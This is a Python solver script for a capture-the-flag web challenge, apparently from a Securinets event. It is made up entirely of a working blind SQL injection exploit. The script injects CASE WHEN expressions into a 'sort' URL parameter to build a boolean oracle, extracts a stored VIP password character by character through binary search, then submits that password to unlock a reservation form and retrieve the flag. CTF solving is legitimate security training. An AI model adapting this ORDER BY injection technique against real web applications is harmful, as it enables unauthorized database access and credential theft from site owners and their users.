#!/usr/bin/env python3

import argparse
import html
import re
import ssl
import urllib.parse
import urllib.request
import http.cookiejar


def build_opener(insecure=False):
    jar = http.cookiejar.CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(jar)]
    if insecure:
        context = ssl._create_unverified_context()
        handlers.append(urllib.request.HTTPSHandler(context=context))
    return urllib.request.build_opener(*handlers)


def request(opener, url, data=None):
    if data is not None:
        data = urllib.parse.urlencode(data).encode()
    with opener.open(url, data=data, timeout=15) as response:
        return response.read().decode("utf-8", errors="replace")


def movie_order(opener, base_url, expression):
    page = request(opener, base_url.rstrip("/") + "/?" + urllib.parse.urlencode({"sort": expression}))
    return [int(value) for value in re.findall(r'href="/reserve\.php\?id=(\d+)"', page)]


def is_true(opener, base_url, true_order, false_order, condition):
    expression = f"CASE WHEN {condition} THEN id ELSE -id END"
    order = movie_order(opener, base_url, expression)
    if order == true_order:
        return True
    if order == false_order:
        return False
    raise RuntimeError("Unexpected sort oracle response")


def extract_password(opener, base_url, movie_id):
    true_order = movie_order(opener, base_url, "CASE WHEN 1=1 THEN id ELSE -id END")
    false_order = movie_order(opener, base_url, "CASE WHEN 1=2 THEN id ELSE -id END")
    if not true_order or not false_order or true_order == false_order:
        raise RuntimeError("Could not identify the Boolean sort oracle")

    subquery = f"(SELECT password FROM vip_access WHERE movie_id={movie_id})"

    low, high = 0, 64
    while low < high:
        mid = (low + high + 1) // 2
        condition = f"LENGTH({subquery})>{mid}"
        if is_true(opener, base_url, true_order, false_order, condition):
            low = mid
        else:
            high = mid - 1
    length = low

    password = []
    for position in range(1, length + 1):
        low, high = 32, 126
        while low < high:
            mid = (low + high + 1) // 2
            condition = f"ASCII(SUBSTRING({subquery},{position},1))>{mid}"
            if is_true(opener, base_url, true_order, false_order, condition):
                low = mid
            else:
                high = mid - 1
        password.append(chr(low))

    return "".join(password)


def hidden_value(page, name):
    match = re.search(
        rf'name="{re.escape(name)}"\s+value="([^"]*)"',
        page,
    )
    if not match:
        raise RuntimeError(f"Could not find {name} in the reservation page")
    return html.unescape(match.group(1))


def get_flag(opener, base_url, movie_id, password):
    reserve_url = base_url.rstrip("/") + f"/reserve.php?id={movie_id}"
    page = request(opener, reserve_url)
    token = hidden_value(page, "reservation_token")

    request(opener, reserve_url, {
        "movie_id": str(movie_id),
        "action": "unlock",
        "reservation_token": token,
        "password": password,
    })

    page = request(opener, reserve_url)
    token = hidden_value(page, "reservation_token")

    seats = re.findall(r'name="seat_number" value="([^"]+)"', page)
    for seat in seats:
        form_data = {
            "movie_id": str(movie_id),
            "reservation_token": token,
            "guest_name": "solver",
            "seat_number": seat,
        }
        page = request(opener, reserve_url, form_data)
        match = re.search(r'<div class="flag-box">CTF_FLAG:\s*(Securinets\{[^<]+\})</div>', page)
        if match:
            return html.unescape(match.group(1))

    raise RuntimeError("Reservation succeeded only up to a point: no flag was returned")


def main():
    parser = argparse.ArgumentParser(description="Solve the Pathé TEK-UP SQL injection challenge")
    parser.add_argument("url", help="Challenge base URL, for example https://pathe-tekup.example/")
    parser.add_argument("--movie-id", type=int, default=4)
    parser.add_argument("--insecure", action="store_true", help="Disable TLS certificate verification")
    args = parser.parse_args()

    opener = build_opener(args.insecure)
    password = extract_password(opener, args.url, args.movie_id)
    print(f"[+] VIP password: {password}")
    flag = get_flag(opener, args.url, args.movie_id, password)
    print(f"[+] Flag: {flag}")


if __name__ == "__main__":
    main()
